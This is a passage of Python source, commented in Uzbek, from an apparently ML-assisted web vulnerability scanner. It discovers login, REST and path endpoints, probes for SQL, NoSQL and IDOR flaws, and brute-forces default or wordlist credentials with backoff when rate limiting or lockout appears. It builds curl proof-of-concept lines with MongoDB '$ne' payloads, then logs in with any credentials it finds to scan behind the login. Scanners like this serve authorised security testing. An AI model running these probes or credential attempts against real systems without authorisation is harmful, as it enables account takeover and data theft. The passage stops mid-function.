    # SPA/REST ilovalar uchun API login — saytning JS'idan endpoint/maydonlarni topib,
    # JSON va form ikkalasini sinaymiz (HTML forma bo'lmasa ham ishlaydi — universal)
    if include_login:
        hint_eps, hint_uf, hint_pf, hint_extras, hint_enc = harvest_login_hints(tgt, progress)
        api_login = discover_api_login(tgt, progress, extra_paths=hint_eps,
                                       user_keys=hint_uf, pass_keys=hint_pf, extras=hint_extras,
                                       preferred_enc=hint_enc)
        if api_login:
            eps.append({"type": "auth", "mode": "json", "path": api_login["path"],
                        "api_plan": api_login})
            if res is not None:
                res.log.append(f"API login avtomatik topildi: {api_login['path']} "
                               f"[{api_login['enc']}], maydonlar user={api_login['user_keys'][:3]}")
    # formalar/havolalardan parametrlarni topish (shu crawl'da IDOR nomzodlari ham yig'iladi)
    idor_cands = []
    params = discover_params(tgt, progress, seeds=seeds, idor_out=idor_cands)
    if params:
        eps += params
        if res is not None:
            res.log.append(f"{len(params)} ta parametr avtomatik topildi: "
                           + ", ".join(f"{e['path']}[{e['param']},{e['where']}]" for e in params[:8]))
    if idor_cands:
        eps += idor_cands
        if res is not None:
            res.log.append(f"{len(idor_cands)} ta IDOR nomzodi aniqlandi: "
                           + ", ".join(f"{e['path']}[{e['param']}={e['own']},{e['where']}]" for e in idor_cands[:6]))
    # --------- UNIVERSAL SQLi: REST API, path, header, JSON body ---------
    # Crawl topgan parametrlarga qo'shimcha: REST API endpointlarni zondlash
    existing_sigs = {(e.get("path", "").split("?")[0], e.get("param"), e.get("where")) for e in eps}
    rest_eps = discover_rest_endpoints(tgt, progress)
    rest_new = [e for e in rest_eps if (e["path"], e["param"], e["where"]) not in existing_sigs]
    if rest_new:
        eps += rest_new
        if res is not None:
            res.log.append(f"REST API zondlash: {len(rest_new)} ta yangi endpoint: "
                           + ", ".join(f"{e['path']}[{e['param']},{e['where']}]" for e in rest_new[:8]))

    # Path-asosidagi SQLi (/api/users/1 → inject into path segment)
    path_eps = discover_path_sqli(tgt, progress)
    if path_eps:
        eps += path_eps
        if res is not None:
            res.log.append(f"Path-SQLi: {len(path_eps)} ta path-segment endpoint: "
                           + ", ".join(e["path"] for e in path_eps[:6]))

    # PHP PATH_INFO SQLi (auth.php/profile, page.php/view/5 — segment injektsiya)
    existing_sigs2 = {(e.get("path", "").split("?")[0], e.get("param"), e.get("where")) for e in eps}
    php_eps = discover_php_pathinfo_sqli(tgt, progress)
    php_new = [e for e in php_eps if (e["path"], e["param"], e["where"]) not in existing_sigs2]
    if php_new:
        eps += php_new
        if res is not None:
            res.log.append(f"PHP path-info SQLi: {len(php_new)} ta endpoint: "
                           + ", ".join(f"{e['path']}[{e['param']},{e['where']}]" for e in php_new[:8]))

    # Header injection tekshiruvi (X-Forwarded-For, Referer, va h.k.)
    header_eps = discover_header_sqli(tgt, progress=progress)
    if header_eps:
        eps += header_eps
        if res is not None:
            res.log.append(f"Header-SQLi: {len(header_eps)} ta sarlavha: "
                           + ", ".join(e["param"] for e in header_eps))

    # JSON body SQLi (POST /api/... ga JSON tanasida injektsiya)
    json_eps = discover_json_body_sqli(tgt, progress)
    if json_eps:
        eps += json_eps
        if res is not None:
            res.log.append(f"JSON body SQLi: {len(json_eps)} ta endpoint: "
                           + ", ".join(f"{e['path']}[{e['param']}]" for e in json_eps[:6]))

    # umumiy zaxira guess'lar
    # Hintlardan olingan user/pass kalitlarni fallback uchun saqlash
    _fb_uks = list(dict.fromkeys((hint_uf if include_login else [])
                                  + ["login", "username", "email", "user", "tel", "phone", "Phone"]))
    _fb_pks = list(dict.fromkeys((hint_pf if include_login else [])
                                  + ["password", "pass", "parol", "Password", "Parol"]))
    if include_login and not login:
        eps.append({"type": "auth", "path": "/login"})
        # Login topilmagan bo'lsa, standart yo'llarni JSON API sifatida ham sinab ko'ramiz
        for fallback_path in ["/login", "/api/login", "/auth/login", "/signin",
                              "/api/auth/login", "/api/v1/login", "/api/v1/auth/login"]:
            eps.append({"type": "auth", "mode": "json", "path": fallback_path,
                        "api_plan": {"path": fallback_path, "enc": "json",
                                     "user_keys": _fb_uks,
                                     "pass_keys": _fb_pks, "extras": {}}})
            eps.append({"type": "auth", "mode": "json", "path": fallback_path,
                        "api_plan": {"path": fallback_path, "enc": "form",
                                     "user_keys": _fb_uks,
                                     "pass_keys": _fb_pks, "extras": {}}})
        if res is not None:
            res.log.append("universal default-cred: login topilmadi — zaxira yo'llar JSON/form sinaladi")
    # Login topilgan bo'lsa, lekin API login topilmagan bo'lsa —
    # shu login yo'lini JSON API sifatida ham sinab ko'ramiz (universal)
    if include_login and login and not api_login:
        eps.append({"type": "auth", "mode": "json", "path": login,
                    "api_plan": {"path": login, "enc": "json",
                                 "user_keys": _fb_uks,
                                 "pass_keys": _fb_pks, "extras": {}}})
        # form-encoded ham sinab ko'ramiz
        eps.append({"type": "auth", "mode": "json", "path": login,
                    "api_plan": {"path": login, "enc": "form",
                                 "user_keys": _fb_uks,
                                 "pass_keys": _fb_pks, "extras": {}}})
        if res is not None:
            res.log.append(f"universal default-cred: {login} JSON va form sifatida ham sinaladi")
    if not params and not rest_new:
        eps.append({"type": "sqli", "path": "/search", "param": "q"})
    eps.append({"type": "idor", "path": "/profile", "param": "id", "own": 1, "others": [2, 3, 4]})
    # NoSQL injection — login/API endpointlarni avtomatik zondlash (JSON va qavs-notatsiya)
    nq = _nosqli_candidates(tgt, login, res) if include_nosqli else []
    if nq:
        eps += nq
        if res is not None:
            res.log.append(f"{len(nq)} ta NoSQL zond nuqtasi aniqlandi: "
                           + ", ".join(f"{e['path']}[{e['where']}]" for e in nq[:6]))
    return eps


def _nosqli_candidates(tgt, login_path=None, res=None):
    """Login/API endpointlarни NoSQL (MongoDB operator) injeksiyasi uchun avtomatik zondlaydi.
       Mavjud (404/405 emas) login POST nuqtalariga json va qavs-notatsiya zondlarini qo'yadi."""
    cands, seen = [], set()

    def add(path, where):
        key = (path.split("?")[0], where)
        if key in seen:
            return
        seen.add(key)
        cands.append({"type": "nosqli", "path": path.split("?")[0], "param": "password",
                      "user": "username", "user_value": "admin", "where": where, "method": "POST"})

    # 1) topilgan login sahifasining forma action'i (qavs-notatsiya/body)
    probe = []
    if login_path:
        try:
            r = tgt.s.get(urljoin(tgt.base_url + "/", login_path.lstrip("/")),
                          timeout=tgt.timeout, allow_redirects=True)
            m = FORM_RE.search(r.text)
            if m:
                attrs = {k.lower(): v for k, v in FORM_ATTR_RE.findall(m.group(1))}
                act = attrs.get("action") or (login_path if login_path != "/" else "/login")
                probe.append("/" + act.lstrip("/"))
        except Exception:  # noqa: BLE001
            pass
    # 2) umumiy login POST nuqtalari
    for p in ("/api/login", "/login", "/auth/login", "/signin", "/api/auth", "/session"):
        probe.append(p)

    for p in probe:
        url = urljoin(tgt.base_url + "/", p.lstrip("/"))
        try:
            rr, _ = tgt.post(url, {"username": "zz_probe", "password": "zz_probe"})
        except Exception:  # noqa: BLE001
            continue
        if rr.status_code in (404, 405):
            continue
        ct = rr.headers.get("content-type", "")
        if "api" in p or "application/json" in ct:
            add(p, "json")        # JSON tana: {"password":{"$ne":...}}
        else:
            add(p, "body")        # qavs-notatsiya: password[$ne]=...
            add(p, "json")        # ba'zi formalar JSON ham qabul qiladi
    return cands[:6]


# --------------------------------------------------------------- Default credentials
LOCKOUT_RE = re.compile(r"(too many|locked|lockout|rate.?limit|try again later|ko'p urinish|bloklandi)", re.I)


def check_default_creds(tgt: Target, login_url, user_field, pass_field, model, classes, res: ScanResult, threshold,
                        verify=True, extra_creds=None, credlist=None, userlist=None, passlist=None,
                        brute=False, max_attempts=500, progress=None):
    """UNIVERSAL default credential tekshiruvi — har qanday login turi uchun ishlaydi.
    Ketma-ket 3 usulni sinaydi:
      1) HTML form-data (CSRF + hidden fields bilan)
      2) JSON API (cascade login)
      3) Form-encoded API (cascade login)
    Birinchi ishlaganini ishlatadi. Topilganda to'xtaydi."""
    from .wordlists import build_candidates
    from .access_verify import verify_default_creds, verify_default_creds_json, _cascade_login, _login_attempt

    creds = build_candidates(extra_creds, credlist, userlist, passlist, brute, max_attempts)
    classes_l = list(classes)

    # ===== USULNI ANIQLASH: qaysi encoding ishlashini birinchi nomzodda sinab ko'ramiz =====
    # Strategiya: probe so'rov yuborib, server qaysi formatni qabul qilishini aniqlaymiz
    methods = []  # [(nomi, sinash_funksiyasi, verify_funksiyasi), ...]

    # --- 1) HTML form-data ---
    login_state = {}
    html_form_ok = False
    try:
        base_r, base_t, uf_html, pf_html = attempt_login(
            tgt, login_url, "zz_nouser_zz", "zz_wrongpass_zz", login_state)
        if base_r.status_code not in (404, 405):
            html_form_ok = True
            if login_state.get("hidden"):
                res.log.append(f"login formasida {len(login_state['hidden'])} ta yashirin maydon: "
                               f"{', '.join(list(login_state['hidden'])[:4])}")
    except requests.RequestException:
        pass

    if html_form_ok:
        def _try_html(u, p):
            return attempt_login(tgt, login_url, u, p, login_state)
        methods.append(("html-form", _try_html, base_r, base_t, uf_html, pf_html))

    # --- 2) JSON API ---
    uks = ["login", "username", "email", "user", "tel", "phone", "Phone"]
    pks = ["password", "pass", "parol", "Password", "Parol"]
    json_ok = False
    try:
        # Birinchi kalit bilan probe — strict server uchun
        jr, _ = _login_attempt(tgt, login_url, "zz_probe_zz", "zz_probe_zz",
                                uks[:1], pks[:1], "json", single_key=True)
        # Rate limit — kutib qayta sinash
        if jr.status_code == 429:
            import time as _time; _time.sleep(3)
            jr, _ = _login_attempt(tgt, login_url, "zz_probe_zz", "zz_probe_zz",
                                    uks[:1], pks[:1], "json", single_key=True)
        ct = jr.headers.get("content-type", "").lower()
        body0 = (jr.text or "").lstrip()[:1]
        is_json_resp = "json" in ct or body0 in "{["
        # Server 200/400/401/403/422 bilan javob bersa — JSON qabul qiladi (405 = POST ruxsat yo'q)
        if jr.status_code in (200, 201, 400, 401, 403, 422) and jr.status_code != 405 and is_json_resp:
            json_ok = True
    except Exception:  # noqa: BLE001
        pass

    if json_ok:
        methods.append(("json-api", None, jr, 0, uks[0], pks[0]))

    # --- 3) Form-encoded API ---
    form_ok = False
    try:
        fr, _ = _login_attempt(tgt, login_url, "zz_probe_zz", "zz_probe_zz",
                                uks[:1], pks[:1], "form", single_key=True)
        if fr.status_code == 429:
            import time as _time; _time.sleep(3)
            fr, _ = _login_attempt(tgt, login_url, "zz_probe_zz", "zz_probe_zz",
                                    uks[:1], pks[:1], "form", single_key=True)
        ct_f = fr.headers.get("content-type", "").lower()
        body0_f = (fr.text or "").lstrip()[:1]
        is_json_f = "json" in ct_f or body0_f in "{["
        if fr.status_code in (200, 201, 400, 401, 403, 422) and (is_json_f or fr.status_code in (401, 403)):
            # HTML form bilan bir xil javob bo'lsa — tashlaymiz (dublikat)
            if html_form_ok and fr.text == base_r.text and fr.status_code == base_r.status_code:
                pass  # HTML form bilan bir xil — tashlaymiz
            else:
                form_ok = True
    except Exception:  # noqa: BLE001
        pass

    if form_ok:
        methods.append(("form-api", None, fr, 0, uks[0], pks[0]))

    if not methods:
        res.log.append(f"default-cred: {login_url} — hech qanday login usuli ishlamadi (404/unreachable)")
        return

    res.log.append(f"default-cred: {len(creds)} nomzod, usullar={[m[0] for m in methods]} ({login_url})")
    if progress:
        progress(f"default-cred: {len(methods)} usul aniqlandi: {[m[0] for m in methods]}")

    # ===== BIRINCHI ISHLAYDIGAN USUL BILAN BARCHA NOMZODLARNI SINASH =====
    found = False
    for method_name, try_fn, base_r_m, base_t_m, uf_m, pf_m in methods:
        if found:
            break
        tried = 0
        # API usullar uchun cascade login ishlatamiz
        confirmed_uk, confirmed_pk = None, None
        enc = "json" if method_name == "json-api" else "form"
        for u, p in creds:
            tried += 1
            if progress and tried % 25 == 0:
                progress(f"default-cred [{method_name}] urinish {tried}/{len(creds)} ...")
            used_uk, used_pk = uks[0], pks[0]  # default
            try:
                if method_name == "html-form":
                    pr, pt, uf_m, pf_m = try_fn(u, p)
                else:
                    if confirmed_uk:
                        pr, _ = _login_attempt(tgt, login_url, u, p, [confirmed_uk], [confirmed_pk],
                                               enc, single_key=True)
                        used_uk, used_pk = confirmed_uk, confirmed_pk
                    else:
                        pr, used_uk, used_pk = _cascade_login(tgt, login_url, u, p, uks, pks, enc)
                    pt = 0
            except requests.RequestException as e:
                res.log.append(f"login urinishi xato [{method_name}] {u}: {e}")
                continue
            # Rate limit
            if pr.status_code == 429 or LOCKOUT_RE.search(pr.text or ""):
                if method_name != "html-form":
                    retried = False
                    for backoff in (3, 6, 12):
                        if progress:
                            progress(f"rate limit, {backoff}s kutilmoqda...")
                        time.sleep(backoff)
                        try:
                            pr, used_uk, used_pk = _cascade_login(tgt, login_url, u, p, uks, pks, enc)
                        except requests.RequestException:
                            break
                        if pr.status_code != 429 and not LOCKOUT_RE.search(pr.text or ""):
                            retried = True
                            break
                    if not retried:
                        res.log.append(f"default-cred [{method_name}]: rate limit ({tried}-urinishda), to'xtatildi")
                        break
                else:
                    res.log.append(f"default-cred [{method_name}]: rate limit ({tried}-urinishda), to'xtatildi")
                    break
            # API usullar uchun kalit saqlash
            if method_name != "html-form" and not confirmed_uk:
                if pr.status_code in (401, 403):
                    confirmed_uk, confirmed_pk = used_uk, used_pk
                elif pr.status_code == 400:
                    body_low = (pr.text or "").lower()
                    if not any(w in body_low for w in ("required", "talab", "kerak", "mandatory")):
                        confirmed_uk, confirmed_pk = used_uk, used_pk
            # ===== MUVAFFAQIYAT TEKSHIRUVI =====
            if method_name == "html-form":
                # ML model + verify
                obs = {"probe_type": "auth",
                       "base_body": base_r_m.text, "base_status": base_r_m.status_code, "base_time": base_t_m,
                       "probe_body": pr.text, "probe_status": pr.status_code, "probe_time": pt, "alt_body": "",
                       "error_body": "", "redirect": pr.status_code in (301, 302, 303),
                       "new_cookie": _had_new_cookie(pr) and not _had_new_cookie(base_r_m), "foreign_marker": False}
                prob = model.predict_proba([obs])[0]
                ml_flag = (int(prob.argmax()) == classes_l.index("default_credential")) and \
                          prob[classes_l.index("default_credential")] >= threshold
                v = {"confirmed": False, "techniques": [], "count": 0}
                if verify:
                    try:
                        v = verify_default_creds(tgt, login_url, uf_m, pf_m, u, p)
                    except Exception as e:  # noqa: BLE001
                        res.log.append(f"default-cred tasdiqlash xatosi: {e}")
                if v["confirmed"] or ml_flag:
                    _emit_access_finding(res, "default_credential", f"{login_url} [{u}/{p}]",
                                         f"standart hisob — login: '{u}', parol: '{p}' — bilan kirish muvaffaqiyatli",
                                         prob, classes, ml_flag, v,
                                         extra={"topilgan login": u, "topilgan parol": p,
                                                "maydonlar": f"{uf_m} / {pf_m}",
                                                "usul": method_name})
                    found = True
                    break
            else:
                # API usullar uchun: muvaffaqiyat — 200/201/302/303
                if pr.status_code in (200, 201, 302, 303):
                    if not confirmed_uk:
                        confirmed_uk, confirmed_pk = used_uk, used_pk
                    verify_uks = [confirmed_uk] + [k for k in uks if k != confirmed_uk]
                    verify_pks = [confirmed_pk] + [k for k in pks if k != confirmed_pk]
                    v = verify_default_creds_json(tgt, login_url, u, p, verify_uks, verify_pks, enc)
                    if v["confirmed"]:
                        prob = [0.0] * len(classes_l)
                        prob[classes_l.index("default_credential")] = 0.99
                        _emit_access_finding(res, "default_credential", f"{login_url} [API {enc}: {u}/{p}]",
                                             f"API login ({enc}) — standart hisob '{u}'/'{p}' bilan kirish muvaffaqiyatli",
                                             prob, classes, False, v,
                                             extra={"topilgan login": u, "topilgan parol": p,
                                                    "turi": f"API login ({enc})",
                                                    "maydonlar": f"{confirmed_uk} / {confirmed_pk}",
                                                    "usul": method_name})
                        found = True
                        break


def _emit_access_finding(res, vtype, location, evidence, prob, classes, ml_flag, v, extra=None):
    from . import TITLE_UZ
    details = {"ehtimolliklar": {c: round(float(p), 3) for c, p in zip(classes, prob)}}
    if extra:
        details.update(extra)
    base_title = TITLE_UZ.get(vtype, vtype)
    if v["confirmed"]:
        names = ", ".join(n for n, _ in v["techniques"])
        title = f"{base_title} — TASDIQLANGAN ({v['count']} tekshiruv)"
        details["tasdiqlash"] = f"✅ Tasdiqlandi ({names})" + ("" if ml_flag else "  [ML belgilamagan — tasdiqlash topdi]")
        details["tasdiqlash tafsiloti"] = [f"{n}: {d}" for n, d in v["techniques"]]
        conf = 0.99
    else:
        title = f"{base_title} — ML shubhasi (tasdiqlanmagan)"
        details["tasdiqlash"] = "⚠️ ML shubha qildi, lekin tekshiruvlar tasdiqlamadi"
        conf = float(prob.max())
    f = Finding(vtype, location, evidence, conf, "Model 2 (Dinamik) + tasdiqlash", details)
    f.title = title
    res.findings.append(f)


# --------------------------------------------------------------- NoSQL injection
def check_nosqli(tgt: Target, url, ep, res: ScanResult):
    """MongoDB operator injektsiyasini aniqlaydi (deterministik)."""
    from .nosqli import verify_nosqli
    try:
        v = verify_nosqli(tgt, url, ep)
    except Exception as e:  # noqa: BLE001
        res.log.append(f"nosqli tekshiruv xatosi: {e}")
        return
    if not v["confirmed"]:
        return
    param = ep.get("param", ep.get("pass", "password"))
    where = ep.get("where", "json")
    names = ", ".join(n for n, _ in v["techniques"])
    details = {"tasdiqlash": f"✅ Tasdiqlandi ({names})",
               "tasdiqlash tafsiloti": [f"{n}: {d}" for n, d in v["techniques"]],
               "injektsiya nuqtasi": f"{where} parametri '{param}'",
               "PoC (takrorlash)": _poc_nosql(url, ep)}
    f = Finding("nosqli", f"{url} [{where}={param}]",
                f"MongoDB operator injektsiyasi (masalan {{'$ne': ...}})",
                0.99, "NoSQL tekshiruv (operator/error)", details)
    f.title = f"{TITLE_UZ['nosqli']} — TASDIQLANGAN ({v['count']} usul)"
    res.findings.append(f)


def _poc_nosql(url, ep):
    import json as _j
    param = ep.get("param", "password")
    if ep.get("where", "json") == "json":
        body = {ep.get("user", "username"): "admin", param: {"$ne": None}} if ep.get("user") else {param: {"$ne": None}}
        return f"curl {url} -H 'Content-Type: application/json' -d '{_j.dumps(body)}'"
    return f"curl '{url}' --data-urlencode '{param}[$ne]='"


# --------------------------------------------------------------- IDOR
def _derive_other_ids(own_id, given):
    """other_ids berilmasa — own_id atrofidagi qo'shni ID'larni avtomatik hosil qiladi."""
    if given:
        return list(given)
    s = str(own_id)
    if s.isdigit():
        n = int(s)
        cand = [n - 1, n + 1, n - 2, n + 2, 1, 2, 3, 1000, 1001]
        return [c for i, c in enumerate(cand) if c >= 0 and c != n and c not in cand[:i]][:6]
    return [1, 2, 3]  # son bo'lmasa — umumiy guess


def check_idor(tgt: Target, url, param, own_id, other_ids, model, classes, res: ScanResult, threshold,
               verify=True, where="query"):
    ep = {"param": param, "where": where}
    fetch = build_idor_fetch(tgt, url, ep, own_id)
    # autentifikatsiyasiz (anonim) so'rov — buzilgan kirish nazoratini tekshirish uchun
    anon = Target(tgt.base_url, delay=tgt.delay)
    unauth_fetch = build_idor_fetch(anon, url, ep, own_id)
    authed = bool(tgt.s.cookies)  # asosiy so'rov sessiya bilanmi (broken-access tekshiruvi uchun)
    try:
        own_r = fetch(own_id)
    except Exception as e:  # noqa: BLE001
        res.log.append(f"idor bazaviy so'rovi xato: {e}")
        return
    if own_r is None:
        return
    own_t = 0.0
    classes_l = list(classes)
    loc_label = {"path": "yo'l (path)", "body": "tana", "json": "JSON", "header": "sarlavha"}.get(where, "query")
    for oid in _derive_other_ids(own_id, other_ids):
        pr = fetch(oid)
        if pr is None:
            continue
        foreign = (pr.status_code == 200 and pr.text != own_r.text
                   and len(pr.text) > 0.4 * max(len(own_r.text), 1))
        obs = {"probe_type": "idor",
               "base_body": own_r.text, "base_status": own_r.status_code, "base_time": own_t,
               "probe_body": pr.text, "probe_status": pr.status_code, "probe_time": 0.0,
               "alt_body": own_r.text, "error_body": "", "new_cookie": False,
               "redirect": pr.status_code in (301, 302, 303), "foreign_marker": foreign}
        prob = model.predict_proba([obs])[0]
        ml_flag = (int(prob.argmax()) == classes_l.index("idor")) and prob[classes_l.index("idor")] >= threshold
        v = {"confirmed": False, "techniques": [], "count": 0}
        if verify:
            try:
                from .access_verify import verify_idor
                v = verify_idor(fetch, own_id, oid, unauth_fetch=unauth_fetch, authed=authed)
            except Exception as e:  # noqa: BLE001
                res.log.append(f"idor tasdiqlash xatosi: {e}")
        if v["confirmed"] or ml_flag:
            _emit_access_finding(res, "idor", f"{url} [{loc_label}: {param}={oid}]",
                                 f"boshqa foydalanuvchi obyekti ({param}={oid}, {loc_label}) ruxsatsiz ochildi",
                                 prob, classes, ml_flag, v)
            # xuddi shu endpointда bitta tasdiqlangan IDOR yetarli — qolgan ID'larni tekshirmaymiz
            if v["confirmed"]:
                break


def _classify(obs, expected, model, classes, res, threshold, location, evidence):
    pr = model.predict_proba([obs])[0]
    best = int(pr.argmax())
    lab = classes[best]
    if lab == expected and lab != "normal" and pr[best] >= threshold:
        try:
            from .explain import explain_dynamic, reason_text
            _, top = explain_dynamic(model, obs)
            reason = reason_text(top)
        except Exception:  # noqa: BLE001
            reason = "—"
        res.findings.append(Finding(lab, location, evidence, pr[best], "Model 2 (Dinamik, RandomForest)",
                                    {"sabab (eng ta'sirli belgilar)": reason,
                                     "ehtimolliklar": {c: round(float(p), 3) for c, p in zip(classes, pr)},
                                     "probe_status": obs.get("probe_status"), "base_status": obs.get("base_status")}))
        return True
    return False


def _run_endpoints(tgt, endpoints, model, classes, res, threshold, progress, on_finding,
                   verify, use_sqlmap, brute, max_attempts, credlist, userlist, passlist, seen):
    """Berilgan endpointlar ro'yxatini tekshiradi; yangi topilmalarni on_finding orqali uzatadi.
       seen — shu paytgacha ko'rilgan topilmalar soni; yangilangan qiymatini qaytaradi."""
    for ep in endpoints:
        ep_path = ep["path"]
        # Absolute path (/ bilan boshlansa) — to'g'ridan-to'g'ri scheme+host ga qo'shish
        # lstrip("/") ISHLATILMAYDI — u PHP path-info URL'larni buzadi
        if ep_path.startswith("/"):
            p = urlparse(tgt.base_url)
            url = f"{p.scheme}://{p.netloc}{ep_path}"
        else:
            url = urljoin(tgt.base_url + "/", ep_path)
        t = ep["type"]
        if progress:
            progress(f"tekshirilmoqda: {t} → {url}")
        if t == "sqli":
            check_sqli(tgt, url, ep.get("param", "id"), model, classes, res, threshold, verify=verify, use_sqlmap=use_sqlmap, ep=ep)
        elif t == "auth":
            # Avval default credential allaqachon topilganmi tekshirish — dublikat oldini olish
            already_found = any(getattr(f, "vuln_type", None) == "default_credential" for f in res.findings)
            if already_found:
                res.log.append(f"default-cred: {url} o'tkazib yuborildi (allaqachon topilgan)")
            elif ep.get("mode") == "json":
                # API sifatida sinash (eski kod bilan moslik uchun)
                check_default_creds_api(tgt, ep.get("api_plan", ep["path"]), model, classes, res, threshold,
                                        extra_creds=ep.get("creds"),
                                        credlist=ep.get("credlist", credlist), userlist=ep.get("userlist", userlist),
                                        passlist=ep.get("passlist", passlist),
                                        brute=ep.get("brute", brute), max_attempts=ep.get("max_attempts", max_attempts),
                                        progress=progress)
            else:
                # UNIVERSAL: HTML form + JSON + form-encoded hammasi sinaydigan funksiya
                check_default_creds(tgt, url, ep.get("user", "username"), ep.get("pass", "password"),
                                     model, classes, res, threshold, verify=verify, extra_creds=ep.get("creds"),
                                     credlist=ep.get("credlist", credlist), userlist=ep.get("userlist", userlist),
                                     passlist=ep.get("passlist", passlist),
                                     brute=ep.get("brute", brute), max_attempts=ep.get("max_attempts", max_attempts),
                                     progress=progress)
        elif t == "idor":
            check_idor(tgt, url, ep.get("param", "id"), ep.get("own", 1), ep.get("others"),
                       model, classes, res, threshold, verify=verify, where=ep.get("where", "query"))
        elif t == "nosqli":
            check_nosqli(tgt, url, ep, res)
        if on_finding:
            for f in res.findings[seen:]:
                on_finding(f)
        seen = len(res.findings)
    return seen


def _discovered_credentials(res, fallback_login_url):
    """1-bosqichda topilgan default hisob(lar)dan avtomatik login uchun ma'lumot oladi.
       (login_url, user, pass) yoki None qaytaradi."""
    for f in res.findings:
        if getattr(f, "vuln_type", None) != "default_credential":
            continue
        det = getattr(f, "details", None) or {}
        u = det.get("topilgan login")
        p = det.get("topilgan parol")
        if u is None or p is None:
            continue
        # login URL — topilmaning joyi ("/login [admin/admin]") yoki fallback
        loc = (getattr(f, "location", "") or "").split(" ")[0] or fallback_login_url
        return loc, u, p
    return None


def scan_target(base_url, endpoints, threshold=0.6, model=None, delay=0.0, progress=None, on_finding=None,
                verify=True, use_sqlmap=False, brute=False, max_attempts=500,
                credlist=None, userlist=None, passlist=None, cookie=None, login=None,
                auto_auth=True) -> ScanResult:
    """endpoints — tekshiriladigan nuqtalar ro'yxati, har biri lug'at:
        {"type":"sqli","path":"/search","param":"q"}
        {"type":"auth","path":"/login","user":"username","pass":"password"}
        {"type":"idor","path":"/profile","param":"id","own":1,"others":[2,3,4]}

    Ikki bosqichli avtomatik tekshiruv:
      1) login QILMASDAN skanerlaydi (umumiy, himoyalanmagan sahifalar).
      2) agar autentifikatsiya mavjud bo'lsa — aniq cookie/login berilgan, yoki
         1-bosqichda default hisob topilgan bo'lsa — sessiya ochib, login ORTIDAGI
         sahifalarni qayta crawl qilib skanerlaydi va yangi topilmalarni qo'shadi.
    """
    model = model or DynamicModel.load()
    classes = model.classes_

    # --------- URL normalizatsiyasi ---------
    # Foydalanuvchi "http://host:port/login" bersa, base_url faqat "http://host:port" bo'lishi kerak.
    # Path qismi ("/login") — login endpoint sifatida alohida saqlanadi.
    # Bu base_url + "/" = "http://host:port/" bo'lishini ta'minlaydi (bosh sahifa).
    _pu = urlparse(base_url.rstrip("/"))
    _given_path = _pu.path or "/"
    if _given_path not in ("/", ""):
        # Path bor — base_url'ni root'ga qisqartiramiz
        actual_base = f"{_pu.scheme}://{_pu.netloc}"
        given_login_path = _given_path  # masalan "/login"
    else:
        actual_base = base_url
        given_login_path = None

    tgt = Target(actual_base, delay=delay)
    res = ScanResult("dynamic", base_url)

    # --------- 1-BOSQICH: autentifikatsiyasiz (login qilmasdan) ---------
    if progress:
        progress("1-bosqich: login QILMASDAN skanerlanmoqda ...")
    res.log.append("1-bosqich: autentifikatsiyasiz skanerlash")
    explicit_eps = bool(endpoints)
    if not endpoints:
        if progress:
            progress("endpointlar avtomatik aniqlanmoqda ...")
        endpoints = _auto_endpoints(tgt, res, progress)
        # Foydalanuvchi bergan path'ni birinchi auth endpoint sifatida qo'shish
        # (agar u hali ro'yxatda bo'lmasa). check_default_creds endi UNIVERSAL —
        # HTML form + JSON + form-encoded hammani o'zi sinaydi.
        if given_login_path:
            existing_auth_paths = {e["path"] for e in endpoints if e.get("type") == "auth"}
            if given_login_path not in existing_auth_paths:
                endpoints.insert(0, {"type": "auth", "path": given_login_path})
                res.log.append(f"Foydalanuvchi bergan path login sifatida qo'shildi: {given_login_path}")
    seen = _run_endpoints(tgt, endpoints, model, classes, res, threshold, progress, on_finding,
                          verify, use_sqlmap, brute, max_attempts, credlist, userlist, passlist, 0)

    # --------- PII EXPOSURE: autentifikatsiyasiz shaxsiy ma'lumotlar tekshiruvi ---------
    try:
        from .pii_exposure import check_pii_exposure
        # Yangi sessiya — cookie'siz (autentifikatsiyasiz holda tekshirish)
        pii_tgt = Target(actual_base, delay=delay)
        pii_count = check_pii_exposure(pii_tgt, res, progress=progress, on_finding=on_finding)
        if pii_count:
            res.log.append(f"PII exposure: {pii_count} ta oshkor endpoint aniqlandi")
    except Exception as e:  # noqa: BLE001
        res.log.append(f"PII exposure tekshiruv xatosi: {e}")

    pass1_count = len(res.findings)

    # --------- Autentifikatsiya manbasini aniqlash ---------
    auth_applied = False
    auth_src = None  # "cookie" | "login" | "discovered"
    if cookie:
        auth_src = ("cookie", cookie)
    elif login and login.get("url") and (login.get("user") or login.get("pass")):
        auth_src = ("login", login)
    elif auto_auth:
        # 1-bosqichda topilgan default hisobni qayta ishlatib login ortiga kiramiz
        fallback = (login or {}).get("url") or "/login"
        disc = _discovered_credentials(res, fallback)
        if disc:
            auth_src = ("discovered", disc)

    # --------- 2-BOSQICH: sessiya ochib, login ortidagi sahifalar ---------
    if auth_src:
        kind, data = auth_src
        if kind == "cookie":
            tgt.set_cookies(data)
            auth_applied = True
            res.log.append("2-bosqich: cookie bilan sessiya o'rnatildi (login ortidagi crawl)")
            if progress:
                progress("2-bosqich: cookie bilan autentifikatsiya — himoyalangan sahifalar crawl qilinmoqda")
        else:
            if kind == "login":
                lu = data["url"]; uf = data.get("user_field", "username"); pf = data.get("pass_field", "password")
                uu = data.get("user", ""); pp = data.get("pass", "")
                src_note = "berilgan login"
            else:  # discovered
                lu, uu, pp = data; uf, pf = "username", "password"
                uf, pf = detect_login_fields(tgt, urljoin(tgt.base_url + "/", lu.lstrip("/")), uf, pf, res)
                src_note = f"1-bosqichda topilgan hisob ({uu}/{pp})"
            full_lu = urljoin(tgt.base_url + "/", lu.lstrip("/")) if not lu.startswith("http") else lu
            ok, msg = tgt.login(full_lu, uf, pf, uu, pp)
            auth_applied = ok
            res.log.append(f"2-bosqich: login ({lu}) — {src_note}: {'OK' if ok else 'muvaffaqiyatsiz'} — {msg}")
            if progress:
                progress(f"2-bosqich: login {'OK' if ok else 'muvaffaqiyatsiz'} ({src_note}) — himoyalangan sahifalar crawl qilinmoqda")

    pass2_count = 0
    if auth_applied:
        # login ortidagi sahifalar: qo'nish sahifasidan (masalan /dashboard) boshlab
        # qayta crawl — endi sessiya ochiq, himoyalangan sahifalar ko'rinadi
        seeds = [tgt.landing] if tgt.landing else None
        if seeds and progress:
            progress(f"login'dan keyingi qo'nish sahifasidan crawl: {tgt.landing}")
        # 2-bosqichda login-sahifa va NoSQL qayta zondlash shart emas (auth'ga bog'liq emas,
        # 1-bosqichda bajarilgan) — faqat sessiya bilan yangi (himoyalangan) parametrlarni qidiramiz
        auth_eps = _auto_endpoints(tgt, res, progress, seeds=seeds,
                                   include_login=False, include_nosqli=False)

        def _sig(e):
